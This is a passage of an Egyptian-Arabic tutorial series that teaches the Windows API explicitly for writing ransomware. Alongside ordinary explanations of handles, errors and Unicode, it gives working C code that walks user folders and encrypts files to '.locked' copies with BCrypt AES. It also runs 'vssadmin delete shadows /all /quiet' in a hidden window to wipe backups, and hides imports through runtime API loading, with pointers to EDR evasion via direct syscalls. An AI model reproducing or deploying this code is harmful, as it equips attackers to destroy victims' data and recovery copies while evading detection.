## ال Windows API

في المقال اللي فات شفنا ال imports جوا ال PE file
اسامي functions الملف بيطلبها من Windows. دلوقتي هنستخدمها فعلا

ال Windows API هو الطريقة اللي اي برنامج بيتكلم بيها مع ال OS. عاوز تفتح ملف؟ `CreateFileW`. عاوز تقرأ منه؟ `ReadFile`. عاوز تشفره؟ `BCryptEncrypt`. كل حاجة ال ransomware بيعملها بتمر من هنا

## الطبقات

ال Windows API مش طبقة واحدة. في كذا مستوى:

```
┌──────────────────────────────────────────────┐
│         الكود بتاعك (او ال ransomware)        │
├──────────────────────────────────────────────┤
│    Win32 API (kernel32.dll, user32.dll)       │  ← الاكتر استخداما
├──────────────────────────────────────────────┤
│    NT Native API (ntdll.dll, Nt*/Zw*)        │  ← بيتستخدم عشان يعدي ال EDR
├──────────────────────────────────────────────┤
│    syscall instruction                        │  ← الدخول لل kernel
├──────────────────────────────────────────────┤
│    Windows Kernel (ntoskrnl.exe)              │
└──────────────────────────────────────────────┘
```

ال Win32 API هو اللي بنستخدمه 99% من الوقت. functions زي `CreateFileW` و `ReadFile` كلها هنا

تحته في ال NT Native API. نفس العمليات بس ب interface اقل abstraction. ال function بتاعتها بتبدأ بـ `Nt` او `Zw`. بعض ال ransomware بيستخدمها عشان ال EDR بيحط hooks على ال Win32 layer بس مش دايما بيوصل لل NT layer

تحت الكل في ال syscall. ال instruction اللي بتنقلك من user mode لـ kernel mode. بعض ال malware بيعمل direct syscall يعدي كل ال layers عشان مفيش hook في الدنيا يقدر يمسكه

نفس العملية (فتح ملف) على المستويات المختلفة:

```c
// Win32: سطر واحد واضح
HANDLE hFile = CreateFileW(L"C:\\test.txt", GENERIC_WRITE, 0, NULL,
                            CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);

// NT Native: نفس الحاجة بس كلام اكتر
UNICODE_STRING uFileName;
RtlInitUnicodeString(&uFileName, L"\\??\\C:\\test.txt");
OBJECT_ATTRIBUTES objAttr;
InitializeObjectAttributes(&objAttr, &uFileName, OBJ_CASE_INSENSITIVE, NULL, NULL);
IO_STATUS_BLOCK ioStatus;
HANDLE hFile;
NtCreateFile(&hFile, GENERIC_WRITE | SYNCHRONIZE, &objAttr, &ioStatus,
             NULL, FILE_ATTRIBUTE_NORMAL, 0, FILE_OVERWRITE_IF,
             FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
```

في السلسلة دي هنشتغل بال Win32 API. لما نوصل لموضوع ال evasion هنرجع لل NT Native وال direct syscalls

## كل حاجة HANDLE

في Windows، لما تفتح ملف او process او thread او اي kernel object، بتاخد HANDLE. رقم بيمثل reference لل object ده جوا ال kernel

```c
HANDLE hFile = CreateFileW(...);    // فتحت ملف → اخدت handle
ReadFile(hFile, ...);               // بتستخدم ال handle عشان تقرأ
WriteFile(hFile, ...);              // بتستخدم ال handle عشان تكتب
CloseHandle(hFile);                 // خلصت → قفلت ال handle
```

| النوع | بتفتحه ب | بتقفله ب |
|-------|----------|----------|
| File | CreateFileW | CloseHandle |
| Process | OpenProcess | CloseHandle |
| Thread | CreateThread | CloseHandle |
| Registry Key | RegOpenKeyExW | RegCloseKey |
| Mutex | CreateMutexW | CloseHandle |

قاعدتين لازم تفتكرهم:

**اقفل ال handle لما تخلص.** لو نسيت تقفله ده handle leak. في encryption loop بتعدي على الاف الملفات، لو مقفلتش ال handles هتستهلك ال resources وال ransomware يقع

**`INVALID_HANDLE_VALUE` مش `NULL`.** لما `CreateFileW` يفشل بيرجع `INVALID_HANDLE_VALUE` اللي هو `(HANDLE)-1`. لو عملت check بـ `NULL` مش هتمسك ال error:

```c
HANDLE hFile = CreateFileW(path, GENERIC_READ, 0, NULL,
                            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

// غلط:
if (hFile == NULL) { ... }

// صح:
if (hFile == INVALID_HANDLE_VALUE) {
    DWORD err = GetLastError();
    // هنا تتعامل مع ال error
}
```

## ال Error Handling

لما function من ال Win32 API يفشل، بيرجع قيمة failure (غالبا `FALSE` او `INVALID_HANDLE_VALUE`) وبيحط ال error code في مكان تقدر تقرأه بـ `GetLastError()`

```c
BOOL result = WriteFile(hFile, buffer, size, &bytesWritten, NULL);
if (!result) {
    DWORD err = GetLastError();
    // err = 5   → ERROR_ACCESS_DENIED (مفيش permission)
    // err = 32  → ERROR_SHARING_VIOLATION (ملف مفتوح في process تاني)
    // err = 112 → ERROR_DISK_FULL
}
```

ال `ERROR_SHARING_VIOLATION` مهم جدا لل ransomware. ده بيحصل لما ملف مفتوح في process تاني زي database file مفتوح في SQL Server. عشان كده ال ransomware بيقتل processes معينة (sqlservr.exe, outlook.exe) قبل ما يبدأ التشفير عشان يفك ال file locks

## Unicode (ليه دايما W)

هتلاقي ان كل function ليها نسختين:
- **W** (Wide/Unicode): `CreateFileW` بتتعامل مع UTF-16
- **A** (ANSI): `CreateFileA` بتتعامل مع single-byte characters

دايما استخدم ال W version. ال A بتفشل على file paths فيها حروف مش English. ال ransomware لازم يقدر يشفر ملف اسمه بالعربي او الصيني او اي لغة

```c
// ده هيفشل لو ال path فيه حروف مش ASCII:
CreateFileA("C:\\Données\\fichier.docx", ...);

// ده هيشتغل مع اي path:
CreateFileW(L"C:\\Données\\fichier.docx", ...);
```

ال `L` قبل ال string بتخليه wide string (كل character = 2 bytes). في ال imports لما تشوف `CreateFileW` بتعرف ان الملف بيتعامل مع Unicode paths

## File I/O اللب بتاع اي ransomware

كل ransomware في الدنيا بيعمل نفس ال cycle: افتح ملف → اقرأه → شفر الداتا → اكتبها → اقفل. كل ده بأربع functions:

### CreateFileW افتح الملف

```c
HANDLE hFile = CreateFileW(
    L"C:\\victim\\document.docx",   // ال path
    GENERIC_READ,                    // عاوز اقرأ
    FILE_SHARE_READ,                 // غيري يقدر يقرأ وانا شغال
    NULL,                            // security attributes (مش محتاجين)
    OPEN_EXISTING,                   // الملف لازم يكون موجود
    FILE_FLAG_SEQUENTIAL_SCAN,       // hint لل OS اني هقرأ بالترتيب
    NULL                             // template (مش محتاجين)
);
```

ال `dwCreationDisposition` parameter بيتحكم في السلوك:

| القيمة | المعنى |
|--------|--------|
| CREATE_ALWAYS | انشئ الملف. لو موجود امسحه واعمله من جديد |
| OPEN_EXISTING | افتح ملف موجود. لو مش موجود يفشل |
| CREATE_NEW | انشئ ملف جديد. لو موجود يفشل |
| OPEN_ALWAYS | افتح لو موجود، انشئ لو مش موجود |

ال ransomware بيستخدم `OPEN_EXISTING` عشان يقرأ الملف الاصلي، وبيستخدم `CREATE_ALWAYS` عشان يعمل الملف المشفر

### ReadFile و WriteFile

```c
BYTE buffer[65536];  // 64KB buffer
DWORD bytesRead;

while (ReadFile(hSrc, buffer, sizeof(buffer), &bytesRead, NULL) && bytesRead > 0) {
    // هنا بتشفر ال buffer
    // encrypt(buffer, bytesRead, ...);
    
    DWORD bytesWritten;
    WriteFile(hDst, buffer, bytesRead, &bytesWritten, NULL);
}
```

ده ال pattern الاساسي لل encryption loop. تقرأ chunk، تشفره، تكتبه. تقرأ chunk تاني، وهكذا لحد ما الملف يخلص

### FindFirstFileW / FindNextFileW

```c
WIN32_FIND_DATAW findData;
HANDLE hFind = FindFirstFileW(L"C:\\Users\\*", &findData);

if (hFind != INVALID_HANDLE_VALUE) {
    do {
        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            // ده folder → ادخل جواه recursively
        } else {
            // ده ملف → شفره
            wprintf(L"Found: %s\n", findData.cFileName);
        }
    } while (FindNextFileW(hFind, &findData));
    
    FindClose(hFind);
}
```

ده ازاي ال ransomware بيلف على كل الملفات في ال disk. بيبدأ من root directory وبيدخل كل folder recursively. `findData.cFileName` فيه اسم الملف، `findData.nFileSizeHigh/Low` فيه الحجم، و`findData.dwFileAttributes` بيقولك لو ده folder ولا ملف

## Cryptography APIs

```c
// 1. افتح ال AES algorithm
BCRYPT_ALG_HANDLE hAlg;
BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);

// 2. اعمل key من ال raw bytes
BCRYPT_KEY_HANDLE hKey;
BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, keyBuffer, 32, 0);

// 3. شفر
DWORD cbOutput;
BCryptEncrypt(hKey, plaintext, plaintextLen, NULL,
              iv, 16,
              ciphertext, ciphertextLen, &cbOutput,
              BCRYPT_BLOCK_PADDING);

// 4. نضف
BCryptDestroyKey(hKey);
BCryptCloseAlgorithmProvider(hAlg, 0);
```

ده ال BCrypt API. ال modern crypto API في Windows. ال ransomware بيستخدمه عشان يعمل AES encryption. `BCryptGenRandom` بيولد random bytes لل key وال IV

حاجة مهمة: لما تخلص من ال key في ال memory، لازم تمسحه بـ `SecureZeroMemory`:

```c
SecureZeroMemory(keyBuffer, 32);
```

ليه مش `memset`؟ لان ال compiler ممكن يشيل ال `memset` لو شاف ان ال buffer مش بيتستخدم بعد كده (optimization). `SecureZeroMemory` مضمونة انها هتتنفذ

## Process APIs

```c
// شغل command يمسح ال shadow copies
STARTUPINFOW si = { sizeof(si) };
PROCESS_INFORMATION pi;
CreateProcessW(
    L"C:\\Windows\\System32\\cmd.exe",
    L"cmd.exe /c vssadmin delete shadows /all /quiet",
    NULL, NULL, FALSE,
    CREATE_NO_WINDOW,       // من غير ما يظهر CMD window
    NULL, NULL, &si, &pi
);
WaitForSingleObject(pi.hProcess, INFINITE);
CloseHandle(pi.hProcess);
CloseHandle(pi.hThread);
```

`CREATE_NO_WINDOW` مهم. ال ransomware مش عاوز ال user يشوف CMD window ظاهرة

```c
// افتح process عشان تعمل فيه injection
HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPid);
```

ده هنرجعله بالتفصيل في مقال ال process injection

## Dynamic API Resolution

في مقال ال PE اتكلمنا ان ال imports بتظهر في ال Import Table. ال malware الذكي مش بيحب كده. بيحمل ال functions وقت ال runtime عشان متظهرش في ال static analysis

```c
// بدل ما تعمل import عادي لـ DeleteFileW
// بتحملها manually وقت ال runtime:

typedef BOOL (WINAPI *fn_DeleteFileW)(LPCWSTR);

HMODULE hKernel32 = LoadLibraryW(L"kernel32.dll");
fn_DeleteFileW pDeleteFileW = (fn_DeleteFileW)GetProcAddress(hKernel32, "DeleteFileW");

// دلوقتي تقدر تستخدمها:
pDeleteFileW(L"C:\\victim.txt");
```

كده لو فتحت الملف في PE-bear مش هتلاقي `DeleteFileW` في ال imports. هتلاقي بس `LoadLibraryW` و `GetProcAddress`ومنهم مش هتعرف ال binary بيعمل ايه بالظبط

في مستوى اعلى من كده: بعض ال malware بيعمل hash لاسم ال function بدل ما يكتبه كـ string. كده حتى ال strings مش بتبان. ده موضوع API hashing وهنتكلم عنه في module ال evasion

## الكود الكامل

ده بيجمع كل اللي فات مع بعضه. افتح ملف، اقرأه، شفره، اكتبه:

```c
#include <windows.h>
#include <bcrypt.h>

BOOL EncryptSingleFile(LPCWSTR srcPath, BCRYPT_KEY_HANDLE hKey, PBYTE iv) {
    // open source file
    HANDLE hSrc = CreateFileW(srcPath, GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_FLAG_SEQUENTIAL_SCAN, NULL);
    if (hSrc == INVALID_HANDLE_VALUE)
        return FALSE;

    // build output path: original.docx → original.docx.locked
    WCHAR dstPath[MAX_PATH];
    wsprintfW(dstPath, L"%s.locked", srcPath);

    // create destination file
    HANDLE hDst = CreateFileW(dstPath, GENERIC_WRITE, 0,
                               NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hDst == INVALID_HANDLE_VALUE) {
        CloseHandle(hSrc);
        return FALSE;
    }

    // encrypt in 64KB chunks
    const DWORD CHUNK = 65536;
    PBYTE plainBuf  = (PBYTE)HeapAlloc(GetProcessHeap(), 0, CHUNK);
    PBYTE cipherBuf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, CHUNK + 16);

    DWORD bytesRead, bytesWritten, cbCipher;

    while (ReadFile(hSrc, plainBuf, CHUNK, &bytesRead, NULL) && bytesRead > 0) {
        BCryptEncrypt(hKey, plainBuf, bytesRead, NULL,
                      iv, 16, cipherBuf, CHUNK + 16, &cbCipher, BCRYPT_BLOCK_PADDING);
        WriteFile(hDst, cipherBuf, cbCipher, &bytesWritten, NULL);
    }

    // clean up
    SecureZeroMemory(plainBuf, CHUNK);
    HeapFree(GetProcessHeap(), 0, plainBuf);
    HeapFree(GetProcessHeap(), 0, cipherBuf);
    CloseHandle(hSrc);
    CloseHandle(hDst);

    return TRUE;
}
```

مفيش magic هنا. كل سطر بيستخدم API اتكلمنا عنها:
- `CreateFileW` بـ `OPEN_EXISTING` عشان يفتح الاصلي
- `CreateFileW` بـ `CREATE_ALWAYS` عشان يعمل الملف المشفر
- `ReadFile` في loop بتقرأ 64KB كل مرة
- `BCryptEncrypt` بتشفر كل chunk
- `WriteFile` بتكتب ال ciphertext
- `SecureZeroMemory` بتمسح ال plaintext من ال memory
- `CloseHandle` بتقفل كل حاجة

لما نوصل لمقال ال encryption engine هنبني الكود الكامل. دلوقتي المهم تفهم ان كل operation في ال ransomware هي API call، وكل API call ممكن تتتبعها وتتراقبها
